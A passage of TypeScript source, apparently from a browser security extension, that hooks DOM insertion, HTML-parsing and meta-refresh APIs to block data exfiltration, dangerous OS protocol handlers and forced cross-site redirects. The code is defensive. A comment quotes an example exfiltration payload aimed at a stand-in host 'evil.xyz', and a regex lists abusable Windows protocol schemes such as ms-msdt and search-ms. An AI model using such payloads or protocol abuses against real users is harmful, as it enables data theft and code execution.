  // Dynamic `<meta http-equiv="refresh" content="0;url=...">` guard (exfiltration, OS protocol & stealth cross-site redirect)
  function checkMetaRefreshAllowed(content: string): boolean {
    const refreshUrl = extractMetaRefreshUrl(content);
    if (!refreshUrl) return true;

    if (isActive('runtimeIsolation')) {
      const badScheme = detectDangerousProtocol(refreshUrl);
      if (badScheme) {
        emitSignal({
          type: 'DANGEROUS_PROTOCOL',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            `已阻斷動態 Meta Refresh 呼叫高風險系統協定（${badScheme}:）`,
            `Blocked Dynamic Meta Refresh to High-Risk OS Protocol (${badScheme}:)`
          ),
          summary: pick(
            cfg.locale,
            '網頁腳本試圖透過動態插入 <meta http-equiv="refresh"> 喚起本機系統程式，已被即時攔截。',
            'Page script attempted to invoke a local OS handler via dynamic <meta http-equiv="refresh">. Blocked.'
          ),
          technicalDetail: `Blocked dynamic meta refresh protocol: ${badScheme}:`,
          actionTaken: 'blocked'
        });
        return false;
      }
    }

    if (!checkOutboundRequest(refreshUrl, 0, 'subresource')) {
      return false;
    }

    if (isActive('runtimeIsolation') && window === window.top) {
      const absUrl = resolveUrlSafe(refreshUrl);
      if (absUrl && !isSameSite(location.href, absUrl) && !lastClickedCrossSiteAnchor) {
        emitSignal({
          type: 'POPUNDER_HIJACK',
          score: 45,
          severity: 'medium',
          title: pick(
            cfg.locale,
            '已靜默攔截動態 Meta Refresh 跨站強制跳轉',
            'Silently blocked dynamic Meta Refresh cross-site redirect'
          ),
          summary: pick(
            cfg.locale,
            '網頁腳本試圖動態插入 <meta http-equiv="refresh"> 將目前分頁強制導向外部第三方網域，已被攔截。',
            'Script attempted to inject a dynamic <meta http-equiv="refresh"> redirecting this tab to an external domain. Blocked.'
          ),
          technicalDetail: `Blocked dynamic cross-site meta refresh to ${new SafeURL(absUrl).hostname}`,
          actionTaken: 'blocked',
          silentUi: true
        });
        return false;
      }
    }
    return true;
  }

  // Guard post-insertion `meta.content = '0;url=...'` mutations on `<meta http-equiv="refresh">`
  if (typeof HTMLMetaElement !== 'undefined') {
    const metaContentDesc = Object.getOwnPropertyDescriptor(HTMLMetaElement.prototype, 'content');
    if (metaContentDesc && typeof metaContentDesc.set === 'function') {
      const origMetaContentSet = metaContentDesc.set;
      try {
        Object.defineProperty(HTMLMetaElement.prototype, 'content', {
          configurable: true,
          enumerable: metaContentDesc.enumerable,
          get: metaContentDesc.get,
          set: cloakAsNative(function (this: HTMLMetaElement, val: string): void {
            if ((this.httpEquiv || this.getAttribute('http-equiv') || '').toLowerCase() === 'refresh') {
              if (val && !checkMetaRefreshAllowed(String(val))) return;
            }
            origMetaContentSet.call(this, val);
          }, 'set content')
        });
      } catch {
        // Ignore
      }
    }
  }

  // Pre-insertion guard for `<script type="speculationrules">`, `<style>...url(...)...</style>` & `<meta http-equiv="refresh">`
  function sanitizeSpeculationRulesInNode(node: unknown): void {
    if (!node || typeof node !== 'object') return;
    const checkScript = (s: HTMLScriptElement): void => {
      if ((s.type || '').toLowerCase() !== 'speculationrules') return;
      const urls = extractUrlsFromSpeculationRules(s.textContent || '');
      for (let i = 0; i < urls.length; i++) {
        if (!checkOutboundRequest(urls[i], 0, 'subresource')) {
          // Trusted-Types CSP safe neutralization: never assign raw string to HTMLScriptElement.textContent!
          try {
            origSetAttribute.call(s, 'type', 'application/json');
            s.remove();
          } catch {
            // Ignore
          }
          return;
        }
      }
    };
    const checkStyleTag = (st: HTMLStyleElement): void => {
      if (!checkCssTextAllowed(st.textContent || '')) {
        st.textContent = '';
      }
    };
    const checkMetaTag = (mt: HTMLMetaElement): void => {
      if ((mt.httpEquiv || mt.getAttribute('http-equiv') || '').toLowerCase() !== 'refresh') return;
      const rawContent = mt.getAttribute('content') || mt.content || '';
      if (rawContent && !checkMetaRefreshAllowed(rawContent)) {
        try {
          origSetAttribute.call(mt, 'http-equiv', 'x-basalt-blocked');
          origSetAttribute.call(mt, 'content', '');
          mt.remove();
        } catch {
          // Ignore
        }
      }
    };
    const checkBaseTag = (bt: HTMLBaseElement): void => {
      const rawHref = bt.getAttribute('href') || '';
      if (rawHref && !checkBaseHrefAllowed(rawHref)) {
        try {
          origSetAttribute.call(bt, 'href', '');
          bt.remove();
        } catch {
          // Ignore
        }
      }
    };
    if (typeof HTMLScriptElement !== 'undefined' && node instanceof HTMLScriptElement) {
      checkScript(node);
      return;
    }
    if (typeof HTMLStyleElement !== 'undefined' && node instanceof HTMLStyleElement) {
      checkStyleTag(node);
      return;
    }
    if (typeof HTMLMetaElement !== 'undefined' && node instanceof HTMLMetaElement) {
      checkMetaTag(node);
      return;
    }
    if (typeof HTMLBaseElement !== 'undefined' && node instanceof HTMLBaseElement) {
      checkBaseTag(node);
      return;
    }
    if (
      (typeof Element !== 'undefined' && node instanceof Element) ||
      (typeof DocumentFragment !== 'undefined' && node instanceof DocumentFragment)
    ) {
      const nodes = node.querySelectorAll(
        'script[type="speculationrules" i], style, meta[http-equiv="refresh" i], base[href]'
      );
      for (let i = 0; i < nodes.length; i++) {
        const item = nodes[i];
        if (item instanceof HTMLScriptElement) checkScript(item);
        else if (typeof HTMLStyleElement !== 'undefined' && item instanceof HTMLStyleElement) checkStyleTag(item);
        else if (typeof HTMLMetaElement !== 'undefined' && item instanceof HTMLMetaElement) checkMetaTag(item);
        else if (typeof HTMLBaseElement !== 'undefined' && item instanceof HTMLBaseElement) checkBaseTag(item);
      }
    }
  }

  // Synchronously patch newly mounted `<iframe about:blank>` / `<object>` right inside DOM insertion methods
  // so `window.frames[window.frames.length - 1].fetch` is ALREADY patched before `appendChild` returns!
  function patchFramesInNode(node: unknown): void {
    if (!node || typeof node !== 'object') return;
    if (typeof HTMLIFrameElement !== 'undefined' && node instanceof HTMLIFrameElement) {
      const win = rawIframeCwGet ? rawIframeCwGet.call(node) : node.contentWindow;
      patchSameOriginChildWindow(win);
      return;
    }
    if (typeof HTMLObjectElement !== 'undefined' && node instanceof HTMLObjectElement) {
      patchSameOriginChildWindow(node.contentWindow);
      return;
    }
    if (typeof Element !== 'undefined' && node instanceof Element) {
      const frames = node.querySelectorAll('iframe, object');
      for (let i = 0; i < frames.length; i++) {
        const f = frames[i];
        if (f instanceof HTMLIFrameElement) {
          patchSameOriginChildWindow(rawIframeCwGet ? rawIframeCwGet.call(f) : f.contentWindow);
        } else if (typeof HTMLObjectElement !== 'undefined' && f instanceof HTMLObjectElement) {
          patchSameOriginChildWindow(f.contentWindow);
        }
      }
    }
  }

  const origAppendChild = Node.prototype.appendChild;
  Node.prototype.appendChild = cloakAsNative(function <T extends Node>(this: Node, child: T): T {
    sanitizeSpeculationRulesInNode(child);
    const res = origAppendChild.call(this, child) as T;
    patchFramesInNode(child);
    return res;
  }, 'appendChild');

  const origInsertBefore = Node.prototype.insertBefore;
  Node.prototype.insertBefore = cloakAsNative(function <T extends Node>(this: Node, newNode: T, refNode: Node | null): T {
    sanitizeSpeculationRulesInNode(newNode);
    const res = origInsertBefore.call(this, newNode, refNode) as T;
    patchFramesInNode(newNode);
    return res;
  }, 'insertBefore');

  if (Element.prototype.append) {
    const origAppend = Element.prototype.append;
    Element.prototype.append = cloakAsNative(function (this: Element, ...nodes: (Node | string)[]): void {
      for (let i = 0; i < nodes.length; i++) sanitizeSpeculationRulesInNode(nodes[i]);
      origAppend.apply(this, nodes);
      for (let i = 0; i < nodes.length; i++) patchFramesInNode(nodes[i]);
    }, 'append');
  }

  if (Element.prototype.prepend) {
    const origPrepend = Element.prototype.prepend;
    Element.prototype.prepend = cloakAsNative(function (this: Element, ...nodes: (Node | string)[]): void {
      for (let i = 0; i < nodes.length; i++) sanitizeSpeculationRulesInNode(nodes[i]);
      origPrepend.apply(this, nodes);
      for (let i = 0; i < nodes.length; i++) patchFramesInNode(nodes[i]);
    }, 'prepend');
  }

  const origReplaceChild = Node.prototype.replaceChild;
  if (origReplaceChild) {
    Node.prototype.replaceChild = cloakAsNative(function <T extends Node>(this: Node, newChild: Node, oldChild: T): T {
      sanitizeSpeculationRulesInNode(newChild);
      const res = origReplaceChild.call(this, newChild, oldChild) as T;
      patchFramesInNode(newChild);
      return res;
    }, 'replaceChild');
  }

  for (const method of ['replaceWith', 'before', 'after', 'replaceChildren'] as const) {
    const origMut = Element.prototype[method];
    if (typeof origMut === 'function') {
      Element.prototype[method] = cloakAsNative(function (this: Element, ...nodes: (Node | string)[]): void {
        const parentRef = this.parentElement;
        for (let i = 0; i < nodes.length; i++) sanitizeSpeculationRulesInNode(nodes[i]);
        origMut.apply(this, nodes);
        for (let i = 0; i < nodes.length; i++) patchFramesInNode(nodes[i]);
        if (parentRef) patchFramesInNode(parentRef);
      }, method);
    }
  }

  // Cover `DocumentFragment.prototype` (inherited by `ShadowRoot`!) for `append`, `prepend`, `replaceChildren`
  if (typeof DocumentFragment !== 'undefined') {
    for (const method of ['append', 'prepend', 'replaceChildren'] as const) {
      const origFragMut = DocumentFragment.prototype[method];
      if (typeof origFragMut === 'function') {
        try {
          DocumentFragment.prototype[method] = cloakAsNative(function (
            this: DocumentFragment,
            ...nodes: (Node | string)[]
          ): void {
            for (let i = 0; i < nodes.length; i++) sanitizeSpeculationRulesInNode(nodes[i]);
            origFragMut.apply(this, nodes);
            for (let i = 0; i < nodes.length; i++) patchFramesInNode(nodes[i]);
          }, method);
        } catch {
          // Ignore
        }
      }
    }
  }

  if (Element.prototype.insertAdjacentElement) {
    const origInsertAdjEl = Element.prototype.insertAdjacentElement;
    try {
      Element.prototype.insertAdjacentElement = cloakAsNative(function (
        this: Element,
        where: InsertPosition,
        element: Element
      ): Element | null {
        sanitizeSpeculationRulesInNode(element);
        const res = origInsertAdjEl.call(this, where, element);
        patchFramesInNode(element);
        return res;
      }, 'insertAdjacentElement');
    } catch {
      // Ignore
    }
  }

  // Post-insertion `meta.setAttribute('content', ...)` on `<meta http-equiv="refresh">` is enforced inside
  // the unified `isElementAttributeAllowed` wrapper above (covering `setAttribute`, `setAttributeNS`, and `setAttributeNode`).

  // HTML Parser & DOM Injection Guard: `innerHTML`, `outerHTML`, `ShadowRoot.innerHTML`, `insertAdjacentHTML`
  // - Blocks `<img src="https://evil.xyz/p.gif?d=...">` / inline `url(...)` / `speculationrules` / `<meta refresh>` injected via HTML parser
  // - Synchronously patches `<iframe id="clean">` mounted via `innerHTML` so `window.frames[0].fetch` never escapes!
  const FAST_HTML_FRAME_REGEX = /<(?:iframe|object)\b/i;
  const FAST_SPECULATION_REGEX = /speculationrules/i;
  const FAST_HTML_ALWAYS_INSPECT_REGEX =
    /(?:<base\b|(?:search-ms|search|ms-msdt|ms-officecmd|ms-appinstaller|ms-cxh|ms-its|its|mhtml):)/i;

  function inspectIncomingHtmlAllowed(html: string): boolean {
    if (!html || (html.indexOf('<') === -1 && html.indexOf('url(') === -1)) return true;
    // Sub-microsecond zero-allocation fast path for normal SPA rendering outside active credential windows!
    if (
      !isAnyOutboundExfilWindowActive() &&
      !FAST_HTML_ALWAYS_INSPECT_REGEX.test(html) &&
      !FAST_LOCAL_OR_CUSTOM_PORT_REGEX.test(html)
    ) {
      return true;
    }
    const baseHref = extractBaseHrefFromHtml(html);
    if (baseHref && !checkBaseHrefAllowed(baseHref)) {
      return false;
    }
    const subUrls = extractSubresourceUrlsFromHtml(html);
    for (let i = 0; i < subUrls.length; i++) {
      if (isActive('runtimeIsolation')) {
        const badScheme = detectDangerousProtocol(subUrls[i]);
        if (badScheme) {
          emitSignal({
            type: 'DANGEROUS_PROTOCOL',
            score: 85,
            severity: 'high',
            title: pick(
              cfg.locale,
              `已阻斷動態 HTML 呼叫高風險系統協定（${badScheme}:）`,
              `Blocked Dynamic HTML Invocation of High-Risk OS Protocol (${badScheme}:)`
            ),
            summary: pick(
              cfg.locale,
              '網頁腳本試圖透過動態 HTML 插入喚起本機系統協定，已被即時攔截。',
              'Script attempted to invoke a local OS protocol via dynamic HTML injection. Blocked.'
            ),
            technicalDetail: `Blocked dynamic HTML protocol: ${badScheme}:`,
            actionTaken: 'blocked'
          });
          return false;
        }
      }
      if (!checkOutboundRequest(subUrls[i], 0, 'subresource')) {
        return false;
      }
    }
    if (FAST_SPECULATION_REGEX.test(html)) {
      const specUrls = extractUrlsFromSpeculationRules(html);
      for (let i = 0; i < specUrls.length; i++) {
        if (!checkOutboundRequest(specUrls[i], 0, 'subresource')) {
          return false;
        }
      }
    }
    return true;
  }

  function hookHtmlSetter<T extends object>(proto: T | undefined, prop: 'innerHTML' | 'outerHTML'): void {
    if (!proto) return;
    const desc = Object.getOwnPropertyDescriptor(proto, prop);
    if (!desc || typeof desc.set !== 'function') return;
    const origHtmlSet = desc.set;
    try {
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: desc.enumerable,
        get: desc.get,
        set: cloakAsNative(function (this: Element | ShadowRoot, val: string): void {
          const str = String(val ?? '');
          if (!inspectIncomingHtmlAllowed(str)) {
            return;
          }
          const parentForOuter = prop === 'outerHTML' && 'parentElement' in this ? this.parentElement : null;
          origHtmlSet.call(this, val);
          if (FAST_HTML_FRAME_REGEX.test(str)) {
            const container = prop === 'outerHTML' ? parentForOuter : this;
            if (container instanceof Element) {
              patchFramesInNode(container);
            } else if (typeof ShadowRoot !== 'undefined' && container instanceof ShadowRoot) {
              const frames = container.querySelectorAll('iframe, object');
              for (let i = 0; i < frames.length; i++) patchFramesInNode(frames[i]);
            }
          }
        }, `set ${prop}`)
      });
    } catch {
      // Ignore
    }
  }

  if (typeof Element !== 'undefined') {
    hookHtmlSetter(Element.prototype, 'innerHTML');
    hookHtmlSetter(Element.prototype, 'outerHTML');

    if (Element.prototype.insertAdjacentHTML) {
      const origInsertAdj = Element.prototype.insertAdjacentHTML;
      try {
        Element.prototype.insertAdjacentHTML = cloakAsNative(function (
          this: Element,
          position: InsertPosition,
          text: string
        ): void {
          const str = String(text ?? '');
          if (!inspectIncomingHtmlAllowed(str)) {
            return;
          }
          const parent = this.parentElement;
          origInsertAdj.call(this, position, text);
          if (FAST_HTML_FRAME_REGEX.test(str)) {
            patchFramesInNode(parent || this);
          }
        }, 'insertAdjacentHTML');
      } catch {
        // Ignore
      }
    }
  }

  if (typeof ShadowRoot !== 'undefined') {
    hookHtmlSetter(ShadowRoot.prototype, 'innerHTML');
  }

  // Chrome 124+ Declarative Shadow DOM HTML Parser Guard (`Element.prototype.setHTMLUnsafe` / `ShadowRoot.prototype.setHTMLUnsafe`)
  function hookSetHTMLUnsafe(proto: object | undefined): void {
    if (!proto) return;
    const pAny = proto as Record<string, unknown>;
    const origSetUnsafe = pAny.setHTMLUnsafe;
    if (typeof origSetUnsafe !== 'function') return;
    try {
      pAny.setHTMLUnsafe = cloakAsNative(function (this: Element | ShadowRoot, html: string): void {
        const str = String(html ?? '');
        if (!inspectIncomingHtmlAllowed(str)) {
          return;
        }
        (origSetUnsafe as (val: string) => void).call(this, html);
        if (FAST_HTML_FRAME_REGEX.test(str)) {
          if (this instanceof Element) {
            patchFramesInNode(this);
          } else if (typeof ShadowRoot !== 'undefined' && this instanceof ShadowRoot) {
            const frames = this.querySelectorAll('iframe, object');
            for (let i = 0; i < frames.length; i++) patchFramesInNode(frames[i]);
          }
        }
      }, 'setHTMLUnsafe');
    } catch {
      // Ignore
    }
  }

  if (typeof Element !== 'undefined') hookSetHTMLUnsafe(Element.prototype);
  if (typeof ShadowRoot !== 'undefined') hookSetHTMLUnsafe(ShadowRoot.prototype);

  // Close `document.write` / `document.writeln` & `Range.createContextualFragment` HTML parser & iframe-escape gaps!
  for (const writeMethod of ['write', 'writeln'] as const) {
    const origDocWrite = Document.prototype[writeMethod];
    if (typeof origDocWrite === 'function') {
      try {
        Document.prototype[writeMethod] = cloakAsNative(function (this: Document, ...chunks: string[]): void {
          const combined = chunks.join('');
          if (!inspectIncomingHtmlAllowed(combined)) {
            return;
          }
          origDocWrite.apply(this, chunks);
          if (FAST_HTML_FRAME_REGEX.test(combined) && this.documentElement) {
            patchFramesInNode(this.documentElement);
          }
        }, writeMethod);
      } catch {
        // Ignore
      }
    }
  }

  if (typeof Range !== 'undefined' && Range.prototype.createContextualFragment) {
    const origCreateFrag = Range.prototype.createContextualFragment;
    try {
      Range.prototype.createContextualFragment = cloakAsNative(function (this: Range, fragment: string): DocumentFragment {
        const str = String(fragment ?? '');
        if (!inspectIncomingHtmlAllowed(str)) {
          // Trusted-Types CSP safe empty fragment (avoids passing raw '' string to TrustedHTML sink!)
          return document.createDocumentFragment();
        }
        return origCreateFrag.call(this, fragment);
      }, 'createContextualFragment');
    } catch {
      // Ignore
    }
  }

  // v1.8.7 Close `DOMParser.prototype.parseFromString(html, 'text/html' | 'image/svg+xml' | 'application/xhtml+xml')` -> `appendChild` second-order bypass!
  if (typeof DOMParser !== 'undefined' && DOMParser.prototype.parseFromString) {
    const origParseFromString = DOMParser.prototype.parseFromString;
    try {
      DOMParser.prototype.parseFromString = cloakAsNative(function (
        this: DOMParser,
        str: string,
        type: DOMParserSupportedType
      ): Document {
        const mime = String(type || '').toLowerCase();
        if (mime === 'text/html' || mime === 'image/svg+xml' || mime === 'application/xhtml+xml') {
          if (!inspectIncomingHtmlAllowed(String(str ?? ''))) {
            // Trusted-Types CSP safe empty Document (never passes raw '' string to TrustedHTML sink!)
            if (mime === 'text/html' && document.implementation?.createHTMLDocument) {
              return document.implementation.createHTMLDocument('');
            }
            if (document.implementation?.createDocument) {
              return document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'html', null);
            }
          }
        }
        return origParseFromString.call(this, str, type);
      }, 'parseFromString');
    } catch {
      // Ignore
    }
  }

  // v1.9.1 Close Chrome 124+ static `Document.parseHTMLUnsafe(html)` parser bypass (Trusted-Types CSP safe!)
  const docCtorAny = typeof Document !== 'undefined' ? (Document as unknown as Record<string, unknown>) : null;
  if (docCtorAny && typeof docCtorAny.parseHTMLUnsafe === 'function') {
    const origParseHTMLUnsafe = docCtorAny.parseHTMLUnsafe as (html: string) => Document;
    try {
      docCtorAny.parseHTMLUnsafe = cloakAsNative(function (html: string): Document {
        if (!inspectIncomingHtmlAllowed(String(html ?? ''))) {
          if (document.implementation?.createHTMLDocument) {
            return document.implementation.createHTMLDocument('');
          }
        }
        return origParseHTMLUnsafe.call(Document, html);
      }, 'parseHTMLUnsafe');
    } catch {
      // Ignore
    }
  }
})();
